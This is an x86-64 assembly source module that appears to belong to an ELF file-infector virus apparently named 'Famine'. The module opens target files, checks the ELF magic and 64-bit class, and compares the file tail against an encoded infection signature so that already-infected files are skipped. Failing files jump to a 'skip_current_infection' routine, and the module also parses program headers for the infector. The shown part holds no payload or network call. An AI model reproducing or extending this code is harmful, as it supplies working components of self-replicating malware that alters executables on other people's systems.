bits 64

%include "srcs/syscall_macros.s"
%include "srcs/elf_struc.s"

%define SEEK_END 2
%define SEEK_SET 0
%define MAGIC_NBRS 0x464C457F
%define ELFCLASS64 2

extern malloc
extern s_elf_info
extern s_file_buffer
extern skip_current_infection

section .text
    global parse_elf
	global find_phdr


parse_elf:
	jmp setup_elf_info



; Allocate and setup elf_info structure
; Start by reading the data and store it to then update
; the Elf Header, Program headers, Section headers
; rdi elf name
setup_elf_info: 
	push rbx
    push rbp

	mov rbp, rdi ; elf file name

	; Creating s_elf_info

	call check_ehdr
	mov rdi, s_elf_info_size
	call malloc
	cmp rax, 0
	jle abort_setup_elf_info

	mov rbx, rax ; s_elf_info
	mov rdi, rbx
	mov rdx, rbp
	call setup_buffers
	mov rdi, rax
	call setup_ehdr
	mov rdi, qword[rax + s_elf_info.ehdr]
	mov rdi, rbx
	call setup_phdrs

	pop rbp
    pop rbx
	

    ret

abort_setup_elf_info:
    pop rbp
    pop rbx
    add rsp, 8 ; cancel original call, no ret needed
    jmp skip_current_infection

; rdi elf_info
; rdx file_name
setup_buffers:
	push rbx
	push rbp
	push r12
	push r13
	; Open the elf
	mov r13, rdi; elf_info
    open rdx
	cmp rax, 0
	jl abort_setup_buffers

    mov rbx, rax ; fd

    lseek rbx, SEEK_END

    mov rbp, rax  ; file size
	;inc rbp
    lseek rbx, SEEK_SET  ; reset file cursor

    mov rdi, rbp
    call malloc
	cmp rax, 0
	jle abort_setup_buffers

    mov r12 , rax  ; file buffer

	; Store the data into the buffer
    read rbx, r12, rbp

	lea r8, [r12 + rbp - 0x34]
    mov rax, 0x27287e203e292a28
    cmp qword [r8 + 0x00], rax
	jne continue_set_up
    mov rax, 0x2120656e696d6146
    cmp qword [r8 + 0x08], rax
	jne continue_set_up
    mov rax, 0x2079422728202927
    cmp qword [r8 + 0x10], rax
	jne continue_set_up
    mov rax, 0x6d6e65647a6f636c
    cmp qword [r8 + 0x18], rax
	jne continue_set_up
    mov rax, 0x61687720646e6120
    cmp qword [r8 + 0x20], rax
	jne continue_set_up
    mov rax, 0x207e2927696d617a
    cmp qword [r8 + 0x28], rax
	jne continue_set_up
    cmp dword [r8 + 0x30], 0x292a283c
	jne continue_set_up
	jmp abort_setup_buffers

	continue_set_up:
	
	; Setting up file_buffer

	mov qword [r13 + s_elf_info.file_buffer + s_file_buffer.buffer], r12
	mov qword [r13 + s_elf_info.file_buffer + s_file_buffer.size], rbp
	close rbx

	mov rax, r13	
	
	pop r13
	pop r12
	pop rbp
	pop rbx
	
	ret

abort_setup_buffers:
	pop r13
	pop r12
	pop rbp
	pop rbx
  add rsp, 8 ; cancel original call, no ret needed
	pop rbp    ; pop setup_elf_info
  pop rbx
  add rsp, 8 ; cancel original call, no ret needed
	jmp skip_current_infection

; rdi elf_info
setup_ehdr:
	push rbx
	mov rbx, [rdi + s_elf_info.file_buffer + s_file_buffer.buffer] ; address of the buffer (start with ehdr)
	mov qword [rdi + s_elf_info.ehdr], rbx ; put inside elf_info at ehdr
	mov rax, rdi
	pop rbx
	ret

; rdi elf_info
setup_phdrs:
	push rbx
	push rbp
	mov rbx, [rdi + s_elf_info.file_buffer + s_file_buffer.buffer] ; address of the buffer 
	mov rbp, [rbx + s_Elf64_Ehdr.e_phoff] ; offset of phdrs
	add rbx, rbp ; phdrs adress
	mov qword [rdi + s_elf_info.phdrs], rbx
	mov rax, rdi
	pop rbp
	pop rbx
	ret

; rdi file_name
check_ehdr:
	mov r8, rdi
	open r8
	mov r8, rax ; fd
	sub rsp, 16
	mov r9, rsp
	read r8, r9, 5
	cmp rax, 5
	close r8
	jl abort_check_ehdr
	mov r8d, [r9]
	cmp r8d, MAGIC_NBRS
	jne abort_check_ehdr 
	movzx r9, byte [r9 + 4]; store the 4th bytes (EI_CLASS) inside r8 
	cmp r9, ELFCLASS64
	jne abort_check_ehdr
	add rsp, 16
	ret

abort_check_ehdr:
	add rsp, 16
	add rsp, 8 ; cancel original call, no ret needed
	pop rbp    ; setup_elf_info
  pop rbx
  add rsp, 8 ; cancel original call, no ret needed
	jmp skip_current_infection

; rdi elf_info
; rsi phdr type
; rdx phdr flags
find_phdr:
	push rbx
	mov rcx, 0; Counter
	mov rbx, [rdi + s_elf_info.ehdr] ; ehdr
	mov r8, [rdi + s_elf_info.phdrs] ; first phdr
	movzx r9, word [rbx + s_Elf64_Ehdr.e_phnum] ; phdr nb_entries
	movzx r10, word [rbx + s_Elf64_Ehdr.e_phentsize]; phdr entries_size
	jmp find_phdr_loop

find_phdr_loop:
	cmp rcx, r9
	je find_phdr_end 
	lea r8, [r8 + r10]
	inc rcx
	jmp find_phdr_check

find_phdr_check:
	mov r11d, dword [r8 + s_Elf64_Phdr.p_type]
	cmp r11d, esi
	jne find_phdr_loop
	mov eax, dword [r8 + s_Elf64_Phdr.p_flags]
	and rax, rdx
	cmp rax, rdx
	jne find_phdr_loop
	jmp find_phdr_end

find_phdr_end:
	mov rax, r8
	pop rbx
	ret
